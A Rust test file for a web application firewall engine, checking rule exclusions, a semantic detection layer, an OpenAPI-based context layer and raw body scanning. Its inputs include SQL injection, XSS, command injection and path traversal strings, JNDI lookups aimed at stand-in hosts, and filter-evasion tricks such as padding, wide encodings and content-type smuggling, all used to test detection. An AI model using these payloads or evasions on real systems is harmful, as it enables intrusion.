    assert_eq!(
        ids(&steering.inspect(&get("/"), &policy)),
        ["steering-rule-target-excluded"]
    );
    // A control rule reads only TX, which cannot be excluded: nothing changes.
    let policy = Policy {
        excluded_targets: vec![exclusion(1, 1, "ARGS", "q")],
        ..block()
    };
    assert!(waf().inspect(&get("/?r=hello"), &policy).signals.is_empty());
    // A detection rule says nothing.
    let policy = Policy {
        excluded_targets: vec![exclusion(10, 10, "ARGS", "q")],
        ..block()
    };
    assert!(waf().inspect(&get("/?r=hello"), &policy).signals.is_empty());
}

#[test]
fn a_value_the_policy_takes_from_the_rules_stays_with_the_semantic_layer() {
    let rules = "SecRule ARGS \"@rx ^never$\" \"id:942100,phase:2,deny,tag:'attack-sqli'\"\n";
    let waf = waf_with(rules);
    let policy = Policy {
        excluded_targets: vec![exclusion(942100, 942100, "ARGS", "q")],
        ..semantic_block()
    };
    // Leaving `q` out of a noisy SQL injection rule does not give up the
    // semantic layer on `q`.
    let decision = waf.inspect(&get("/search?q=1%27%20OR%20%271%27%3D%271"), &policy);
    assert_eq!(
        decision.cause,
        Some(Cause::Semantic {
            kind: mxwaf_engine::Kind::Sqli
        }),
        "{:?}",
        ids(&decision)
    );
}

fn semantic_exclusion(kind: mxwaf_engine::Kind, collection: &str, name: &str) -> SemanticExclusion {
    SemanticExclusion {
        kind,
        collection: collection.to_string(),
        name: name.to_string(),
    }
}

#[test]
fn a_semantic_exclusion_holds_one_kind_on_one_value() {
    use mxwaf_engine::Kind;
    let waf = waf_with("");
    let policy = Policy {
        semantic_exclusions: vec![
            semantic_exclusion(Kind::Sqli, "ARGS", "q"),
            semantic_exclusion(Kind::Xss, "REQUEST_COOKIES", "prefs"),
        ],
        ..semantic_block()
    };
    let sqli = "1%27%20OR%20%271%27%3D%271";
    // Held back on `q`, in any case of the name, and said why.
    for name in ["q", "Q"] {
        let decision = waf.inspect(&get(&format!("/search?{name}={sqli}")), &policy);
        assert_eq!(
            decision.action,
            Action::Allow,
            "{name}: {:?}",
            ids(&decision)
        );
        assert!(ids(&decision).contains(&"semantic-sqli"));
        let held = decision
            .signals
            .iter()
            .find(|s| s.id == "semantic-held-back")
            .expect("said why");
        assert!(String::from_utf8_lossy(&held.message).starts_with("The policy leaves ARGS_GET:"));
    }
    // Another argument, or another kind on `q`, still blocks.
    assert_eq!(
        waf.inspect(&get(&format!("/search?r={sqli}")), &policy)
            .action,
        Action::Block { status: 403 }
    );
    assert_eq!(
        waf.inspect(&get("/search?q=127.0.0.1%3Bwhoami"), &policy)
            .cause,
        Some(Cause::Semantic {
            kind: Kind::CommandInjection
        })
    );
    // `ARGS:q` is the body's `q` as much as the query string's.
    let mut form = get("/search");
    form.method = b"POST".to_vec();
    form.headers.push((
        b"Content-Type".to_vec(),
        b"application/x-www-form-urlencoded".to_vec(),
    ));
    form.body = format!("q={sqli}").into_bytes();
    assert_eq!(
        waf.inspect(&form, &semantic_block()).action,
        Action::Block { status: 403 }
    );
    assert_eq!(waf.inspect(&form, &policy).action, Action::Allow);
    // A cookie by its name.
    let mut cookie = get("/");
    cookie.headers.push((
        b"Cookie".to_vec(),
        b"prefs=%3Cscript%3Ealert(1)%3C%2Fscript%3E".to_vec(),
    ));
    assert_eq!(
        waf.inspect(&cookie, &semantic_block()).action,
        Action::Block { status: 403 }
    );
    assert_eq!(waf.inspect(&cookie, &policy).action, Action::Allow);
}

#[test]
fn a_semantic_exclusion_the_engine_cannot_apply_refuses_the_request() {
    use mxwaf_engine::Kind;
    for (bad, why) in [
        (
            semantic_exclusion(Kind::Sqli, "REQUEST_HEADERS", "x"),
            "cannot be excluded",
        ),
        (
            semantic_exclusion(Kind::Sqli, "ARGS", ""),
            "names no member",
        ),
        (
            semantic_exclusion(Kind::Sqli, "ARGS", "/q/"),
            "not one exact name",
        ),
        (
            semantic_exclusion(Kind::Sqli, "ARGS", "json"),
            "whole JSON body",
        ),
    ] {
        let policy = Policy {
            semantic_exclusions: vec![bad.clone()],
            ..semantic_block()
        };
        let decision = waf_with("").inspect(&get("/?q=1"), &policy);
        assert_eq!(decision.cause, Some(Cause::InvalidPolicy), "{bad:?}");
        let message = String::from_utf8_lossy(&decision.signals[0].message).into_owned();
        assert!(message.contains(why), "{bad:?}: {message}");
    }
}

#[test]
fn the_semantic_layer_says_when_it_did_not_run_or_saw_only_part() {
    let off = waf_with("SecRuleEngine Off\n");
    let decision = off.inspect(&get("/?q=1%27%20OR%20%271%27%3D%271"), &semantic_block());
    assert!(
        ids(&decision).contains(&"semantic-not-run"),
        "{:?}",
        ids(&decision)
    );

    let waf = waf_with("");
    // Padding a value does not hide what follows it.
    let padded = format!("/?q={}%27%20OR%20%271%27%3D%271", "+".repeat(20 << 10));
    let decision = waf.inspect(&get(&padded), &semantic_block());
    assert_eq!(
        decision.cause,
        Some(Cause::Semantic {
            kind: mxwaf_engine::Kind::Sqli
        })
    );
    // More than the layer looks at: said so, and blocked like a body cut
    // short unless the policy inspects prefixes.
    let huge = format!(
        "/?a={}&q={}",
        "a".repeat((512 << 10) - 4096),
        "b".repeat(20 << 10)
    );
    let decision = waf.inspect(&get(&huge), &semantic_block());
    let truncated = decision
        .signals
        .iter()
        .find(|s| s.id == "semantic-value-truncated")
        .expect("reported");
    assert_eq!(truncated.location, "ARGS_GET:q");
    assert_eq!(decision.cause, Some(Cause::SemanticIncomplete));
    let prefix = Policy {
        truncated_body: TruncatedBody::InspectPrefix,
        ..semantic_block()
    };
    // The route asked this layer to block; the policy on bodies has no say here.
    assert_eq!(
        waf.inspect(&get(&huge), &prefix).cause,
        Some(Cause::SemanticIncomplete)
    );
    // Still encoded after the last round: said so.
    let decision = waf.inspect(&get("/?q=%2525252527"), &semantic_block());
    assert!(ids(&decision).contains(&"semantic-decoding-incomplete"));
}

#[test]
fn xml_text_after_a_long_node_is_still_analyzed() {
    let waf = waf_with("SecRule REQUEST_HEADERS:Content-Type \"@contains xml\" \"id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=XML\"\n");
    let mut request = get("/");
    request.method = b"POST".to_vec();
    request
        .headers
        .push((b"Content-Type".to_vec(), b"application/xml".to_vec()));
    request.body = format!(
        "<r><a>{}</a><b>../../../../etc/passwd</b></r>",
        "x".repeat(20 << 10)
    )
    .into_bytes();
    let decision = waf.inspect(&request, &semantic_block());
    assert_eq!(
        decision.cause,
        Some(Cause::Semantic {
            kind: mxwaf_engine::Kind::PathTraversal
        }),
        "{:?}",
        ids(&decision)
    );
}

fn combining() -> Policy {
    Policy {
        mode: Mode::Block,
        semantic: Semantic::Combine,
        truncated_body: TruncatedBody::Block,
        ..Policy::default()
    }
}

#[test]
fn combining_blocks_when_a_rule_and_the_semantic_layer_agree() {
    // The rule only scores: on its own it does not block.
    let waf = waf_with(
        "SecRule ARGS \"@contains OR\" \"id:942100,phase:2,pass,t:none,tag:'attack-sqli',msg:'x'\"\n",
    );
    let attack = get("/?q=1%27%20OR%20%271%27%3D%271");
    let decision = waf.inspect(&attack, &combining());
    assert_eq!(
        decision.cause,
        Some(Cause::Combined {
            kind: mxwaf_engine::Kind::Sqli,
            rule_id: 942100
        })
    );
    assert!(ids(&decision).contains(&"semantic-agrees"));
    // Recording: the same agreement is reported, nothing blocks.
    let recording = Policy {
        semantic: Semantic::Record,
        ..combining()
    };
    let decision = waf.inspect(&attack, &recording);
    assert_eq!(decision.action, Action::Allow);
    assert!(ids(&decision).contains(&"semantic-agrees"));
    // The semantic layer alone does not block when combining.
    let alone = waf.inspect(&get("/?q=1%27%20or%20%271%27%3D%271"), &combining());
    assert_eq!(alone.action, Action::Allow, "{:?}", ids(&alone));
    assert!(ids(&alone).contains(&"semantic-sqli"));
    // A rule for another kind of attack is no agreement.
    let other = waf_with(
        "SecRule ARGS \"@contains OR\" \"id:932100,phase:2,pass,t:none,tag:'attack-rce',msg:'x'\"\n",
    );
    assert_eq!(other.inspect(&attack, &combining()).action, Action::Allow);
}

#[test]
fn an_uncertain_finding_needs_a_rule_on_the_same_value() {
    let waf = waf_with(
        "SecRule ARGS \"@contains /etc/passwd\" \"id:932160,phase:2,pass,t:none,tag:'attack-rce',msg:'x'\"\n",
    );
    // A command in backticks is medium confidence.
    let same = waf.inspect(&get("/?q=%60cat%20/etc/passwd%60"), &combining());
    assert_eq!(
        same.cause,
        Some(Cause::Combined {
            kind: mxwaf_engine::Kind::CommandInjection,
            rule_id: 932160
        }),
        "{:?}",
        ids(&same)
    );
    // The rule matched another value.
    let elsewhere = waf.inspect(&get("/?q=%60cat%20-n%60&r=/etc/passwd"), &combining());
    assert_eq!(elsewhere.action, Action::Allow, "{:?}", ids(&elsewhere));
}

#[test]
fn combining_follows_what_the_rules_were_told() {
    let waf = waf_with(
        "SecRule REQUEST_FILENAME \"@streq /health\" \"id:1,phase:1,pass,nolog,allow\"\n\
         SecRule ARGS \"@contains OR\" \"id:942100,phase:2,pass,t:none,tag:'attack-sqli',msg:'x'\"\n",
    );
    let decision = waf.inspect(&get("/health?q=1%27%20OR%20%271%27%3D%271"), &combining());
    assert_eq!(decision.action, Action::Allow);
    // The rule after `allow` is out of reach, so there is nothing to agree with.
    assert!(!ids(&decision).contains(&"semantic-agrees"));
}

#[test]
fn excluding_a_rule_only_tagged_to_agree_does_not_release_findings() {
    // Rule 932236 is a command rule; template findings agree with command
    // rules but are not released when one is excluded.
    let waf = waf_with(
        "SecRule ARGS \"@contains jndi\" \"id:932236,phase:2,pass,t:none,tag:'attack-rce',msg:'x'\"\n",
    );
    let excluded = Policy {
        excluded_rules: vec![(932236, 932236)],
        ..semantic_block()
    };
    let decision = waf.inspect(&get("/?x=$%7Bjndi:ldap://203.0.113.5/a%7D"), &excluded);
    assert_eq!(
        decision.cause,
        Some(Cause::Semantic {
            kind: mxwaf_engine::Kind::TemplateInjection
        }),
        "{:?}",
        ids(&decision)
    );
}

#[test]
fn a_rule_agrees_on_every_value_it_matched_not_only_the_last() {
    let waf = waf_with(
        "SecRule ARGS \"@contains /etc/passwd\" \"id:932160,phase:2,pass,t:none,tag:'attack-rce',msg:'x'\"\n",
    );
    // The rule matches q and then z; the uncertain finding is on q.
    let decision = waf.inspect(
        &get("/?q=%60cat%20/etc/passwd%60&z=/etc/passwd"),
        &combining(),
    );
    assert_eq!(
        decision.cause,
        Some(Cause::Combined {
            kind: mxwaf_engine::Kind::CommandInjection,
            rule_id: 932160
        }),
        "{:?}",
        ids(&decision)
    );
}

#[test]
fn combining_blocks_what_the_semantic_layer_could_not_finish() {
    let waf = waf_with("");
    let huge = format!("/?a={}&q=x", "a".repeat(600 << 10));
    let decision = waf.inspect(&get(&huge), &combining());
    assert_eq!(decision.cause, Some(Cause::SemanticIncomplete));
}

#[test]
fn findings_that_block_are_never_the_ones_left_out() {
    let waf = waf_with(
        "SecRule ARGS:z \"@contains /etc/passwd\" \"id:932160,phase:2,pass,t:none,tag:'attack-rce',msg:'x'\"\n",
    );
    // Forty certain findings no rule agrees with, then one uncertain finding
    // a rule does agree with.
    let mut uri = String::from("/?");
    for i in 0..40 {
        uri.push_str(&format!("a{i}=1%27%20OR%20%271%27%3D%271&"));
    }
    uri.push_str("z=%60cat%20/etc/passwd%60");
    let decision = waf.inspect(&get(&uri), &combining());
    assert_eq!(
        decision.cause,
        Some(Cause::Combined {
            kind: mxwaf_engine::Kind::CommandInjection,
            rule_id: 932160
        })
    );
    assert!(ids(&decision).contains(&"semantic-findings-left-out"));
    // The finding that blocked is listed.
    assert!(decision
        .signals
        .iter()
        .any(|s| s.id == "semantic-command-injection" && s.location == "ARGS_GET:z"));
}

#[test]
fn a_body_asked_to_be_read_as_a_form_that_is_json_is_read_as_json() {
    let rules = "SecRule REQUEST_HEADERS:Content-Type \"@beginsWith text/plain\" \"id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=URLENCODED\"\n\
                 SecRule REQBODY_PROCESSOR \"@streq JSON\" \"id:3,phase:2,pass,msg:'json'\"\n\
                 SecRule ARGS \"@contains attack\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n";
    let waf = waf_with(rules);
    let post = |body: &str| {
        let mut request = get("/");
        request.method = b"POST".to_vec();
        request
            .headers
            .push((b"Content-Type".to_vec(), b"text/plain".to_vec()));
        request.body = body.as_bytes().to_vec();
        request
    };
    let blocking = Policy {
        mode: Mode::Block,
        semantic: Semantic::Off,
        malformed_body: ReadFailure::Block,
        raw_scan: RawScan::Off,
        ..Policy::default()
    };
    // JSON escapes are read as what they spell.
    let decision = waf.inspect(&post(" {\"q\":\"att\\u0061ck\"}"), &blocking);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 2 }));
    let found: Vec<(&str, &str)> = decision
        .signals
        .iter()
        .map(|s| (s.id.as_str(), s.location.as_str()))
        .collect();
    assert!(found.contains(&("2", "ARGS:json.q")), "{found:?}");
    assert!(ids(&decision).contains(&"3"), "{found:?}");
    assert!(ids(&decision).contains(&"body-read-as-json"));
    // A JSON string with no bracket, as it stands: read as JSON too.
    let decision = waf.inspect(&post("\"att\\u0061ck\""), &blocking);
    assert_eq!(
        decision.cause,
        Some(Cause::Rule { rule_id: 2 }),
        "{:?}",
        ids(&decision)
    );
    assert!(ids(&decision).contains(&"body-read-as-json"));
    // Holding a bracket and not parsing: malformed, not cut as a form.
    for body in [
        "{\"q\":\"x\",}",
        "[1,",
        "\u{feff}{\"q\":1",
        "{q=attack",
        "[1,2] q=attack",
        " x{\"q\":1}",
        "/**/{\"q\":1}",
        "a[0]=1",
    ] {
        let decision = waf.inspect(&post(body), &blocking);
        assert_eq!(decision.cause, Some(Cause::MalformedBody), "{body}");
    }
    // Not a JSON document: cut as a form, as asked.
    for body in ["q=attack", "say \"attack\" twice", "a=b c"] {
        let decision = waf.inspect(&post(body), &blocking);
        assert!(
            ids(&decision).contains(&"body-read-as-form"),
            "{body}: {:?}",
            ids(&decision)
        );
        assert!(!ids(&decision).contains(&"body-read-as-json"), "{body}");
    }
}

#[test]
fn what_a_request_adds_to_its_source_counts_detection_only() {
    use mxwaf_engine::Kind;
    // Rule 10 is an XSS rule at CRITICAL; rule 99 turns the score into a
    // block and carries no attack tag.
    let blocked = waf().inspect(&get("/?q=<script>"), &block());
    assert_eq!(blocked.attack.rules, [10]);
    assert_eq!(blocked.attack.points, 5 + 10);
    // Observing, the same is counted: it is what detection found.
    let observed = waf().inspect(
        &get("/?q=<script>"),
        &Policy {
            mode: Mode::Observe,
            ..block()
        },
    );
    assert_eq!(observed.attack, blocked.attack);
    // A clean request adds nothing.
    assert_eq!(
        waf().inspect(&get("/?q=hello"), &block()).attack,
        mxwaf_engine::Attack::default()
    );
    // An excluded rule adds nothing.
    let excluded = Policy {
        excluded_targets: vec![exclusion(10, 10, "ARGS", "q")],
        ..block()
    };
    assert_eq!(
        waf().inspect(&get("/?q=<script>"), &excluded).attack.points,
        0
    );
    // A semantic finding counts by confidence, unless it is held back.
    let none = waf_with("");
    let sqli = "/?q=1%27%20OR%20%271%27%3D%271";
    let found = none.inspect(&get(sqli), &semantic_block());
    assert_eq!(found.attack.points, 5 + 10, "{:?}", ids(&found));
    let recorded = none.inspect(
        &get(sqli),
        &Policy {
            semantic: Semantic::Record,
            ..semantic_block()
        },
    );
    assert_eq!(recorded.attack.points, 0);
    // Many attacks in one request are still one request.
    let many: String = (0..40)
        .map(|i| format!("p{i}=1%27%20OR%20%271%27%3D%271"))
        .collect::<Vec<_>>()
        .join("&");
    let capped = none.inspect(&get(&format!("/?{many}")), &semantic_block());
    assert_eq!(capped.attack.points, mxwaf_engine::MAX_REQUEST_POINTS);
    // A request a rule switched to detection only adds nothing.
    let relaxed = waf_with(
        "SecRule REQUEST_FILENAME \"@streq /quiet\" \"id:1,phase:1,pass,nolog,ctl:ruleEngine=DetectionOnly\"\n\
         SecRule ARGS \"@contains <script\" \"id:10,phase:2,deny,status:403,tag:'attack-xss',severity:'CRITICAL'\"\n",
    );
    assert_eq!(
        relaxed.inspect(&get("/quiet?q=<script>"), &block()).attack,
        mxwaf_engine::Attack {
            held: true,
            ..mxwaf_engine::Attack::default()
        }
    );
    assert_eq!(
        relaxed
            .inspect(&get("/loud?q=<script>"), &block())
            .attack
            .rules,
        [10]
    );
    let held = none.inspect(
        &get(sqli),
        &Policy {
            semantic_exclusions: vec![semantic_exclusion(Kind::Sqli, "ARGS", "q")],
            ..semantic_block()
        },
    );
    assert_eq!(held.attack.points, 0, "{:?}", ids(&held));
    // A response adds nothing.
    let (waf, request, policy) = (waf(), get("/"), block());
    let (_, response) = waf.begin(&request, &policy).request();
    let answer = mxwaf_engine::Response {
        status: 200,
        ..mxwaf_engine::Response::default()
    };
    assert_eq!(
        response.response(&answer).attack,
        mxwaf_engine::Attack::default()
    );
}

fn context_policy(
    mode: mxwaf_engine::context::ContextMode,
    unknown: mxwaf_engine::context::Unknown,
) -> mxwaf_engine::ContextPolicy {
    let definition = mxwaf_engine::context::Definition::compile(
        br#"{"openapi": "3.1.0", "paths": {
            "/items/{id}": {"get": {"parameters": [
                {"name": "id", "in": "path", "schema": {"type": "integer"}},
                {"name": "page", "in": "query", "schema": {"type": "integer", "minimum": 1}}]},
                "post": {"requestBody": {"required": true, "content": {"application/json": {"schema": {
                    "type": "object", "required": ["n"], "properties": {"n": {"type": "integer"}}}}}}}}}}"#,
        "",
    )
    .expect("valid");
    mxwaf_engine::ContextPolicy {
        definition: std::sync::Arc::new(definition),
        mode,
        unknown_parameters: unknown,
    }
}

#[test]
fn a_body_the_context_layer_could_not_check_is_recorded_and_not_blocked() {
    use mxwaf_engine::context::{ContextMode, Definition, Unknown};
    let waf = waf_with("");
    let definition = Definition::compile(
        br#"{"openapi": "3.1.0", "paths": {"/n": {"post": {}}}}"#,
        "",
    )
    .expect("valid");
    let blocking = Policy {
        context: Some(mxwaf_engine::ContextPolicy {
            definition: std::sync::Arc::new(definition),
            mode: ContextMode::Block,
            unknown_parameters: Unknown::Record,
        }),
        ..block()
    };
    let request = Request {
        method: b"POST".to_vec(),
        uri: b"/n".to_vec(),
        protocol: b"HTTP/1.1".to_vec(),
        headers: vec![
            (b"Host".to_vec(), b"example.com".to_vec()),
            (b"Content-Type".to_vec(), b"application/json".to_vec()),
        ],
        body: b"{}".to_vec(),
        ..Request::default()
    };
    let decision = waf.inspect(&request, &blocking);
    assert_eq!(decision.action, Action::Allow);
    assert!(
        ids(&decision).contains(&"context-unchecked"),
        "{:?}",
        ids(&decision)
    );
}

#[test]
fn the_context_layer_checks_json_bodies_and_never_blocks_a_cut_off_one() {
    use mxwaf_engine::context::{ContextMode, Unknown};
    let waf = waf_with("");
    let blocking = Policy {
        context: Some(context_policy(ContextMode::Block, Unknown::Record)),
        ..block()
    };
    let post = |body: &str, truncated: bool| Request {
        method: b"POST".to_vec(),
        uri: b"/items/7".to_vec(),
        protocol: b"HTTP/1.1".to_vec(),
        headers: vec![
            (b"Host".to_vec(), b"example.com".to_vec()),
            (b"Content-Type".to_vec(), b"application/json".to_vec()),
        ],
        body: body.as_bytes().to_vec(),
        body_truncated: truncated,
        ..Request::default()
    };
    assert_eq!(
        waf.inspect(&post(r#"{"n": 1}"#, false), &blocking).action,
        Action::Allow
    );
    let wrong = waf.inspect(&post(r#"{"n": "x"}"#, false), &blocking);
    assert_eq!(
        wrong.cause,
        Some(Cause::Context {
            signal: "context-invalid-body"
        })
    );
    let empty = waf.inspect(&post("", false), &blocking);
    assert_eq!(
        empty.cause,
        Some(Cause::Context {
            signal: "context-missing-body"
        })
    );
    // Cut off: reported, and left to `truncated_body`, not blocked here.
    let cut = waf.inspect(&post(r#"{"n": "#, true), &blocking);
    assert!(ids(&cut).contains(&"context-incomplete"), "{:?}", ids(&cut));
    assert!(
        !matches!(cut.cause, Some(Cause::Context { .. })),
        "{:?}",
        cut.cause
    );
}

#[test]
fn the_context_layer_records_and_blocks_what_does_not_fit_the_definition() {
    use mxwaf_engine::context::{ContextMode, Unknown};
    let waf = waf_with("");
    let recording = Policy {
        context: Some(context_policy(ContextMode::Record, Unknown::Record)),
        ..block()
    };
    let fine = waf.inspect(&get("/items/7?page=2"), &recording);
    assert!(fine.signals.is_empty(), "{:?}", ids(&fine));
    let wrong = waf.inspect(&get("/items/x?page=0&debug=1"), &recording);
    assert_eq!(wrong.action, Action::Allow);
    assert_eq!(
        ids(&wrong),
        [
            "context-invalid-parameter",
            "context-invalid-parameter",
            "context-unknown-parameter"
        ]
    );
    assert!(wrong.signals.iter().all(|s| s.layer == Layer::Context));
    let blocking = Policy {
        context: Some(context_policy(ContextMode::Block, Unknown::Record)),
        ..block()
    };
    assert_eq!(
        waf.inspect(&get("/elsewhere"), &blocking).cause,
        Some(Cause::Context {
            signal: "context-unknown-path"
        })
    );
    assert_eq!(
        waf.inspect(&get("/items/7"), &Policy { ..blocking.clone() })
            .action,
        Action::Allow
    );
    // An undeclared parameter blocks only when asked to.
    assert_eq!(
        waf.inspect(&get("/items/7?debug=1"), &blocking).action,
        Action::Allow
    );
    let strict = Policy {
        context: Some(context_policy(ContextMode::Block, Unknown::Block)),
        ..block()
    };
    assert_eq!(
        waf.inspect(&get("/items/7?debug=1"), &strict).cause,
        Some(Cause::Context {
            signal: "context-unknown-parameter"
        })
    );
    let allowing = Policy {
        context: Some(context_policy(ContextMode::Block, Unknown::Allow)),
        ..block()
    };
    assert!(waf
        .inspect(&get("/items/7?debug=1"), &allowing)
        .signals
        .is_empty());
    // Observing, the verdict says what blocking would do.
    let observed = waf.inspect(
        &get("/elsewhere"),
        &Policy {
            mode: Mode::Observe,
            ..blocking.clone()
        },
    );
    assert_eq!(observed.action, Action::Allow);
    assert_eq!(observed.verdict, Action::Block { status: 403 });
    // A request a rule let through is reported, not blocked, and says why.
    let allowed = waf_with(
        "SecRule REQUEST_FILENAME \"@streq /elsewhere\" \"id:1,phase:1,pass,nolog,allow\"\n",
    );
    let decision = allowed.inspect(&get("/elsewhere"), &blocking);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(
        ids(&decision),
        ["context-unknown-path", "context-held-back"]
    );
}

fn raw_finding(waf: &Waf, media: &[u8], body: &[u8]) -> bool {
    let decision = waf.inspect(&posted(media, body), &scanning());
    decision.action != Action::Allow
}

#[test]
fn many_short_pieces_do_not_hide_what_follows() {
    let waf = waf_with("");
    let mut body = "aaaa&".repeat(5000);
    body.push_str("1' union select 1,2,3-- -");
    assert!(raw_finding(&waf, b"text/foo", body.as_bytes()));
}

#[test]
fn past_the_budget_the_scan_says_so() {
    let waf = waf_with("");
    let body = "aaaa&".repeat(200_000);
    let decision = waf.inspect(&posted(b"text/foo", body.as_bytes()), &scanning());
    assert_eq!(decision.action, Action::Allow);
    assert!(decision
        .signals
        .iter()
        .any(|s| s.id == "raw-scan-truncated"));
}

#[test]
fn what_the_cuts_would_take_apart_is_read_whole() {
    let waf = waf_with("");
    for body in [
        &b"{\"x\":\"${jndi:ldap://evil.example/a}\",}"[..],
        b"{\"x\":\"1\" or \"1\"=\"1\",}",
        b"x\nbash -c id",
    ] {
        assert!(
            raw_finding(&waf, b"application/json", body),
            "{}",
            String::from_utf8_lossy(body)
        );
    }
}

#[test]
fn a_second_type_among_the_parameters_is_ambiguous() {
    let waf = waf_with("");
    let decision = waf.inspect(
        &posted(
            b"application/x-www-form-urlencoded; application/json",
            b"{\"id\":\"1' union select 1,2,3-- -\"}",
        ),
        &scanning(),
    );
    assert_ne!(decision.action, Action::Allow);
    for fine in [
        &b"application/json; charset=utf-8"[..],
        b"application/json; x=\"a/b;c\"",
    ] {
        let decision = waf.inspect(&posted(fine, b"{}"), &scanning());
        assert!(
            !decision.signals.iter().any(|s| s.id == "body-malformed"),
            "{}",
            String::from_utf8_lossy(fine)
        );
    }
}

#[test]
fn an_encoded_body_is_counted_and_scanned_all_the_same() {
    let waf = waf_with("");
    let encoded = |body: &[u8], coding: &[u8]| {
        let mut request = posted(b"application/x-www-form-urlencoded", body);
        request
            .headers
            .push((b"Content-Encoding".to_vec(), coding.to_vec()));
        request
    };
    let noise = encoded(b"\x1f\x8b\x08\x00\x13\x37", b"gzip");
    let decision = waf.inspect(&noise, &scanning());
    assert_eq!(decision.action, Action::Allow);
    assert!(decision.signals.iter().any(|s| s.id == "body-encoded"));
    let refused = Policy {
        encoded_body: ReadFailure::Block,
        ..scanning()
    };
    assert_ne!(waf.inspect(&noise, &refused).action, Action::Allow);
    // Only the client says it is encoded; a backend may read it as it is.
    let plain = encoded(b"{\"q\":\"1' union select 1,2,3-- -\"}", b"x");
    assert_ne!(waf.inspect(&plain, &scanning()).action, Action::Allow);
}

#[test]
fn line_breaks_do_not_take_sql_apart() {
    let waf = waf_with("");
    assert!(raw_finding(
        &waf,
        b"text/foo",
        b"1'\nunion\nselect\n@@version\nfrom\ndual-- -"
    ));
}

#[test]
fn a_form_that_holds_a_document_is_scanned() {
    let waf = waf_with("");
    assert!(raw_finding(
        &waf,
        b"application/x-www-form-urlencoded",
        b"{\"q\":\"1\\u0027 union select 1,2,3-- -\"}"
    ));
}

#[test]
fn a_quote_does_not_hide_a_second_type() {
    let waf = waf_with("");
    let body = b"{\"q\":\"1\\u0027 union select 1,2,3-- -\"}";
    for media in [
        &b"text/foo; x=\"a\\\"b\"; application/json"[..],
        b"text/foo; x=\"; application/json",
    ] {
        let decision = waf.inspect(&posted(media, body), &scanning());
        assert!(
            decision.signals.iter().any(|s| s.id == "body-malformed"),
            "{}",
            String::from_utf8_lossy(media)
        );
    }
}

#[test]
fn wide_text_behind_other_characters_is_scanned() {
    let waf = waf_with("");
    let mut wide: Vec<u8> = "中"
        .repeat(130)
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();
    wide.extend("1' union select 1,2,3-- -".bytes().flat_map(|b| [b, 0]));
    assert!(raw_finding(&waf, b"application/json", &wide));
}

#[test]
fn wide_text_is_scanned_without_its_nuls() {
    let waf = waf_with("");
    let wide: Vec<u8> = "{\"q\":\"1' union select 1,2,3-- -\"}"
        .bytes()
        .flat_map(|b| [b, 0])
        .collect();
    assert!(raw_finding(&waf, b"application/json", &wide));
}

#[test]
fn a_route_that_refuses_malformed_bodies_still_does_when_padded() {
    let waf = waf_with("");
    let mut request = posted(
        b"application/json",
        format!("{{\"a\":1,,\"q\":\"{}\"}}", "x".repeat(4096)).as_bytes(),
    );
    request.body_truncated = true;
    let refused = Policy {
        malformed_body: ReadFailure::Block,
        ..scanning()
    };
    assert_ne!(waf.inspect(&request, &refused).action, Action::Allow);
}

#[test]
fn a_long_value_of_a_cut_body_costs_one_copy_of_its_path() {
    let waf = waf_with("");
    let mut body = format!("{{\"{}\":[", "k".repeat(500 << 10));
    body.push_str(&"\"\",".repeat(170_000));
    let mut request = posted(b"application/json", body.as_bytes());
    request.body_truncated = true;
    let started = std::time::Instant::now();
    let _ = waf.inspect(&request, &scanning());
    assert!(
        started.elapsed() < std::time::Duration::from_secs(10),
        "{:?}",
        started.elapsed()
    );
}

#[test]
fn wide_text_is_read_in_every_way() {
    let waf = waf_with("");
    let wide = |text: &str, unit: usize, front: usize| -> Vec<u8> {
        text.bytes()
            .flat_map(|b| {
                let mut c = vec![0; unit];
                c[front] = b;
                c
            })
            .collect()
    };
    for body in [
        wide("{\"q\":\"1' union select 1,2,3-- -\"}", 4, 0),
        wide("{\"q\":\"1' union select 1,2,3-- -\"}", 4, 3),
        wide("{\"q\":\"${jndi:ldap://evil.example/a}\"}", 2, 0),
        wide("<q>&lt;script&gt;alert(1)&lt;/script&gt;</q>", 2, 0),
    ] {
        assert!(raw_finding(&waf, b"application/json", &body));
    }
}

#[test]
fn a_type_behind_paired_quotes_is_ambiguous() {
    let waf = waf_with("");
    let decision = waf.inspect(
        &posted(
            b"application/x-www-form-urlencoded; x=\"; text/xml; y=\"",
            b"a=1",
        ),
        &scanning(),
    );
    assert!(decision.signals.iter().any(|s| s.id == "body-malformed"));
    let fine = waf.inspect(
        &posted(
            b"application/json; start-info=\"text/xml; charset=utf-8\"",
            b"{}",
        ),
        &scanning(),
    );
    assert!(!fine.signals.iter().any(|s| s.id == "body-malformed"));
}

#[test]
fn a_form_that_starts_as_another_format_is_scanned() {
    let waf = waf_with("");
    for body in [
        &b"\xef\xbb\xbf{\"q\":\"1\\u0027 union select 1,2,3-- -\"}"[..],
        b"<q>1&#39; union select 1,2,3-- -</q>",
    ] {
        assert!(raw_finding(
            &waf,
            b"application/x-www-form-urlencoded",
            body
        ));
    }
}

#[test]
fn escapes_and_line_breaks_together_do_not_take_sql_apart() {
    let waf = waf_with("");
    assert!(raw_finding(
        &waf,
        b"text/foo",
        b"{\"q\":\"1\\u0027\nunion\nselect\n1,2-- -\"}"
    ));
}
